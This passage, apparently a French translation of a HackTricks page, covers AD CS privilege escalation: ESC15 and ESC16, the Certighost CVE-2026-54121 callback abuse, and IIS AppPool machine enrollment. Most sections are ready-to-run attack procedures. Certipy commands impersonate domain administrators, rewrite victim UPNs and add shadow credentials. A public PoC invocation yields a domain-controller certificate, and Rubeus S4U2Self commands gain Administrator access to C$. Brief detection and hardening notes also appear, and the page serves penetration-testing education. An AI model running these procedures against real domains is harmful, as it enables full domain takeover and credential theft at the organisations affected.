### <span class="translation-source-anchor" id="abuse-7"></span>Exploitation

La [documentation de Certipy sur l’élévation de privilèges](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) contient des exemples d’utilisation plus détaillés.<sup>[[14]](#references)</sup>


La commande `find` de Certipy peut aider à repérer les modèles V1 potentiellement vulnérables à ESC15 si l’autorité de certification n’est pas corrigée.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Scénario A : usurpation directe via Schannel

**Étape 1 : demander un certificat en injectant la stratégie d’application « Client Authentication » et l’UPN de la cible.** L’attaquant `attacker@corp.local` cible `administrator@corp.local` à l’aide du modèle V1 « WebServer » (qui autorise le sujet fourni par le demandeur).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'` : le modèle V1 vulnérable, avec l’option « Le demandeur fournit le sujet ».
- `-application-policies 'Client Authentication'` : injecte l’OID `1.3.6.1.5.5.7.3.2` dans l’extension Application Policies de la CSR.
- `-upn 'administrator@corp.local'` : définit l’UPN dans le SAN pour l’usurpation.

**Étape 2 : s’authentifier via Schannel (LDAPS) à l’aide du certificat obtenu.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Scénario B : usurpation d’identité PKINIT/Kerberos par abus d’un agent d’inscription

**Étape 1 : Demander un certificat à partir d’un modèle V1 (avec « Le demandeur fournit le sujet »), en injectant la stratégie d’application « Agent de demande de certificat ».** Ce certificat est destiné à l’attaquant (`attacker@corp.local`) afin qu’il devienne un agent d’inscription. Aucun UPN n’est spécifié ici pour l’identité propre de l’attaquant, car l’objectif est d’obtenir les capacités d’un agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'` : injecte l’OID `1.3.6.1.4.1.311.20.2.1`.

**Étape 2 : Utiliser le certificat de l’« agent » pour demander un certificat au nom d’un utilisateur privilégié cible.** Cette étape est similaire à ESC3 : le certificat de l’étape 1 est utilisé comme certificat d’agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Étape 3 : S’authentifier en tant qu’utilisateur privilégié à l’aide du certificat « au nom de ».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Extension de sécurité désactivée sur l’autorité de certification (globalement) – ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Explication

**ESC16 (élévation de privilèges via l’absence de l’extension szOID_NTDS_CA_SECURITY_EXT)** désigne la suppression à l’échelle de l’autorité de certification de l’extension SID **szOID_NTDS_CA_SECURITY_EXT** . Il s’agit d’un indicateur de configuration, et non d’une preuve qu’un certificat peut s’authentifier en tant qu’un autre compte. L’usurpation d’identité nécessite également le contrôle des attributs de compte ou du mappage concernés, un modèle d’authentification client auquel le compte peut s’inscrire, ainsi qu’un chemin de mappage de certificat accepté par le contrôleur de domaine ou le service concerné. Un KDC corrigé en mode d’application complète rejette les certificats dépourvus d’extension SID, sauf s’ils disposent d’un autre mappage fort ; la procédure Kerberos ci-dessous, fondée uniquement sur l’UPN, s’applique aux anciens KDC ou à ceux en mode de compatibilité qui acceptent encore un mappage faible. Voir les [conseils de Microsoft sur le mappage des certificats et l’application des règles](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Vous pouvez également consulter cet article pour en savoir plus sur le principe en détail :https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Exploitation

L’exemple historique Kerberos fondé uniquement sur l’UPN ci-dessous s’appuie sur la [documentation ESC16 de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Il nécessite un KDC qui accepte encore le mappage faible résultant ; `StrongCertificateBindingEnforcement=1` n’est plus une option de contournement prise en charge depuis la mise à jour de sécurité Windows du 9 septembre 2025.<sup>[[14]](#references)</sup>

Pour déterminer si l’environnement Active Directory Certificate Services (AD CS) est vulnérable à **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Étape 1 : Lire l’UPN initial du compte de la victime (facultatif, pour la restauration).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Étape 2 : Remplacer l’UPN du compte de la victime par le `sAMAccountName` de l’administrateur cible.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Étape 3 : Si nécessaire, obtenir les identifiants du compte de la « victime » (par exemple, via des identifiants fantômes).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Étape 4 : Demander un certificat en tant qu’utilisateur « victime » à partir d’un modèle d’authentification client auquel le compte peut s’inscrire (par exemple, « Utilisateur »), sur l’autorité de certification configurée pour ESC16.** L’autorité de certification omet l’extension de sécurité SID du certificat émis, mais cela ne suffit pas à établir un mappage d’authentification utilisable. Définir la variable d’environnement du cache d’identifiants Kerberos (commande shell) :

```bash
export KRB5CCNAME=victim.ccache
```

Demandez ensuite le certificat :

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Étape 5 : Rétablissez le UPN du compte « victime ».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Étape 6 : Sur un KDC ancien ou en mode de compatibilité qui accepte cette association faible, authentifiez-vous en tant qu’administrateur cible.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Substitution d’identité par rappel LDAP/LSA malveillant (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Explication

**Certighost** exploite un **chemin de suivi / rappel d’inscription AD CS** dans lequel l’autorité de certification fait confiance aux attributs de requête fournis par le demandeur pour déterminer l’identité à inscrire dans le certificat délivré. Dans le PoC public, la requête spécialement conçue inclut :<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`** : hôte/IP contrôlé par l’attaquant que l’autorité de certification contactera
- **`rmd`** : le **nom DNS du contrôleur de domaine cible** à usurper

Si l’autorité de certification suit cette piste, elle se connectera à l’attaquant via **SMB/LSA (`445`)** et **LDAP (`389`)**. L’attaquant utilise un **compte machine réel** (généralement créé à l’aide du paramètre par défaut **`ms-DS-MachineAccountQuota`**) afin que la session de rappel s’authentifie en tant que principal de domaine valide, mais les services malveillants renvoient les attributs d’identité du **contrôleur de domaine cible** à la place :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Si l’autorité de certification **ne lie pas cryptographiquement l’identité renvoyée au principal de rappel authentifié**, elle peut délivrer un certificat pour le **contrôleur de domaine** , même si la session s’est authentifiée avec le compte machine contrôlé par l’attaquant. Cela rend le bogue conceptuellement différent de **Certifried** : au lieu de réécrire des attributs AD tels que `dNSHostName`, l’attaquant **substitue les données d’identité lors de la résolution par rappel de l’autorité de certification**.<sup>[[2]](#references)</sup>

**Conditions préalables utiles :**

- **Identifiants de domaine** à faibles privilèges
- Possibilité de **créer ou réutiliser un compte ordinateur**
- Connectivité réseau entre l’**autorité de certification** et les **ports `389` et `445`** contrôlés par l’attaquant
- Chemin de requête de l’autorité de certification vulnérable / non corrigé (la mise à jour Microsoft du **14 juillet 2026** a ajouté la **validation du contrôleur de domaine pour `cdc`** ainsi qu’une **comparaison des SID résolus**)

Le fichier **`.pfx`** obtenu peut ensuite servir pour **PKINIT**, ce qui produit un fichier **`.ccache`** et, dans le déroulement du PoC publié, le **hachage NT du contrôleur de domaine cible**, ce qui suffit généralement à **compromettre entièrement le domaine**.

### <span class="translation-source-anchor" id="abuse-9"></span>Exploitation

Le PoC public automatise toute la chaîne :<sup>[[1]](#references)</sup>

1. Créer ou réutiliser un **compte machine** contrôlé par l’attaquant.
2. Démarrer des **écouteurs LDAP et SMB/LSA malveillants** sur les ports `389` et `445`.
3. Soumettez une demande de certificat contenant les attributs **`cdc`** contrôlés par l’attaquant et **`rmd`** de la cible.
4. Laissez l’AC s’authentifier auprès des écouteurs malveillants en tant que compte machine contrôlé, mais répondez aux recherches d’identité avec les attributs du **DC cible** .
5. Recevez un **certificat DC** signé par l’AC, puis utilisez-le pour **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Options d’exécution utiles de la PoC :

- `--listener <ip>` : choisissez explicitement l’adresse IP de rappel annoncée dans `cdc`
- `--computer-name <NAME$>` : réutilisez un compte machine existant au lieu d’en créer un nouveau

**Remarques opérationnelles :**

- La PoC nécessite les privilèges **root** , car elle se lie aux **ports privilégiés** `389` et `445`.
- Une exploitation réussie écrit localement un **DC `.pfx`** et un **Kerberos `.ccache`** .
- Comme le certificat est associé à un **compte de contrôleur de domaine**, les actions suivantes peuvent inclure l’**authentification Kerberos par certificat**, **DCSync** et la réutilisation du **hachage NT de la machine** récupéré.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Inscription de la machine IIS AppPool pour obtenir un compte Administrator sur le même hôte

Un pool IIS exécuté sous l’identité `ApplicationPoolIdentity` utilise le **compte d’ordinateur** de son hôte pour accéder aux ressources réseau. Par conséquent, l’exécution de code en tant que `IIS AppPool\<POOL>` reste peu privilégiée dans le jeton local, mais peut soumettre une demande AD CS que l’AC authentifie en tant que `HOST$` ; il s’agit d’une transition d’identité sortante, et non d’une usurpation de jeton ou d’une élévation locale de type Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Cette chaîne nécessite un hôte IIS joint au domaine, une AC d’entreprise accessible par RPC, un modèle d’authentification machine publié pour lequel l’ordinateur dispose de droits d’inscription, la prise en charge de PKINIT, ainsi qu’une connectivité au KDC et à SMB. Une identité de pool personnalisée modifie le principal sortant ; vérifiez donc que le pool utilise bien `ApplicationPoolIdentity` avant de supposer qu’il s’agit de `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Inscription avec une clé contrôlée par l’attaquant

Générez la paire de clés et la CSR hors du serveur IIS et conservez la clé privée. Soumettez **uniquement la CSR** depuis le processus de travail compromis. La [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) instancie `CertificateAuthority.Request`, définit `CertificateTemplate:Machine`, appelle `ICertRequest::Submit` et renvoie le certificat émis. Utilisez la chaîne de configuration de l’AC `CAHOST\CA-NAME` ; un modèle `Machine` standard construit le sujet à partir d’AD, il n’est donc pas nécessaire de fournir des données de sujet ou de SAN dans la demande.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Associez le certificat renvoyé à la **clé correspondante conservée**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` ne fonctionne que si Windows peut déjà associer le certificat à une clé privée accessible ; pour des fichiers PEM séparés, créez explicitement un fichier PKCS#12 :<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Utilisez le PFX pour PKINIT et conservez le TGT de l’ordinateur renvoyé en base64 au lieu de l’injecter immédiatement :<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self suivi d’une substitution de service sur le même hôte

S4U2Self permet à un service d’obtenir un ticket **pour lui-même** contenant les données d’autorisation d’un autre utilisateur. Avec le TGT de l’ordinateur, Rubeus peut demander ce ticket pour un utilisateur privilégié, remplacer le nom du service dans le KRB-CRED renvoyé par CIFS et l’injecter. Il s’agit du mécanisme local « déléguer à soi-même » : il ne nécessite ni S4U2Proxy ni entrée `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Le ticket substitué ne peut être utilisé que par les services du **même compte d’ordinateur/de la même clé** (ici, CIFS sur `HOST`). Ce n’est pas un ticket Administrator réutilisable sur d’autres machines du domaine. Par ailleurs, le résultat démontré est un accès privilégié SMB/au système de fichiers en tant qu’Administrator ; obtenir un processus local `NT AUTHORITY\SYSTEM` nécessite toujours une étape distincte d’exécution à distance.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Détection et renforcement de la sécurité

- Sur l’AC, corrélez les événements des Services de certificats **4886** (demande reçue) et **4887** (certificat émis) pour repérer les demandes inattendues utilisant le modèle `Machine` par des comptes de serveurs IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Sur les contrôleurs de domaine, l’événement **4768** comprend des champs de certificat lorsque la préauthentification par certificat est utilisée ; déclenchez une alerte en cas de demandes PKINIT de TGT inhabituelles pour des comptes de serveurs web. Recherchez ensuite les demandes **4769** impliquant une identité privilégiée usurpée et le même hôte. Comme Rubeus `/altservice` réécrit côté client le nom du service dans le KRB-CRED, n’exigez pas que le nom du service dans l’événement 4769 côté contrôleur de domaine soit `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Recherchez les cas où `w3wp.exe` accède aux points de terminaison RPC de l’AC, la création inattendue de fichiers ASPX, l’accès aux partages administratifs authentifié par Kerberos et les activités d’extraction de secrets. Limitez si possible l’accès de la couche applicative aux services RPC/KDC/SMB de l’AC et supprimez les droits d’inscription des ordinateurs ou les modèles d’authentification des machines qui ne sont pas nécessaires au fonctionnement.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Compromettre des forêts avec des certificats : explication à la voix passive

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Rupture des relations d’approbation entre forêts par des AC compromises

La configuration de **l’inscription interforêts** est relativement simple. Le **certificat de l’AC racine** de la forêt de ressources est **publié dans les forêts de comptes** par les administrateurs, et les certificats des **AC d’entreprise** de la forêt de ressources sont **ajoutés aux conteneurs `NTAuthCertificates` et AIA de chaque forêt de comptes**. Pour préciser, cette configuration accorde à **l’AC de la forêt de ressources un contrôle complet** sur toutes les autres forêts pour lesquelles elle gère l’infrastructure à clés publiques. Si cette AC est **compromise par des attaquants**, ceux-ci pourraient **forger des certificats** pour tous les utilisateurs des forêts de ressources et de comptes, rompant ainsi la frontière de sécurité de la forêt.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Droits d’inscription accordés à des entités étrangères

Dans les environnements multiforêts, il convient de faire preuve de prudence à l’égard des AC d’entreprise qui **publient des modèles de certificats** permettant aux **utilisateurs authentifiés ou aux entités étrangères** (utilisateurs/groupes externes à la forêt à laquelle appartient l’AC d’entreprise) de bénéficier de **droits d’inscription et de modification**.\
Lors de l’authentification au travers d’une relation d’approbation, AD ajoute le **SID des utilisateurs authentifiés** au jeton de l’utilisateur. Ainsi, si un domaine possède une AC d’entreprise avec un modèle qui **accorde des droits d’inscription aux utilisateurs authentifiés**, un utilisateur d’une autre forêt pourrait éventuellement **s’inscrire à ce modèle**. De même, si un modèle **accorde explicitement des droits d’inscription à une entité étrangère**, cela **crée une relation de contrôle d’accès interforêts**, permettant à une entité d’une forêt de **s’inscrire à un modèle d’une autre forêt**.

Les deux scénarios entraînent une **augmentation de la surface d’attaque** d’une forêt à l’autre. Un attaquant pourrait exploiter les paramètres du modèle de certificat pour obtenir des privilèges supplémentaires dans un domaine externe.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Dépôt PoC CVE-2026-54121 d’aniqfakhrul](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n – Analyse technique de Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blog de SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned : abus des services de certificats Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0 : ESC9, ESC10, interface graphique BloodHound, nouvelles méthodes d’authentification et de requête, et plus encore](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Identifiants fantômes : abus du mappage des comptes par confiance de clé pour prendre le contrôle d’un compte](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – L’histoire de l’utilisation (abusive) des clés améliorées](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Relais vers les services de certificats AD via RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12 : accès shell à l’autorité de certification ADCS avec YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Technique d’abus ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Technique d’abus ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki Certipy – Élévation de privilèges (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu : bien plus qu’un simple ESC AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16 : mauvaise configuration et exploitation](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Retour sur « Delegate 2 Thyself »](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC d’inscription IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Élévation de privilèges depuis IIS AppPool via le point de terminaison RPC AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Identités des pools d’applications](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Spécifications ouvertes Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – commande pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Services de certification d’audit](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Événement 4768 : un ticket d’authentification Kerberos a été demandé](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Événement 4769 : un ticket de service Kerberos a été demandé](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – boîte à outils d’exploitation d’AD CS pour PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
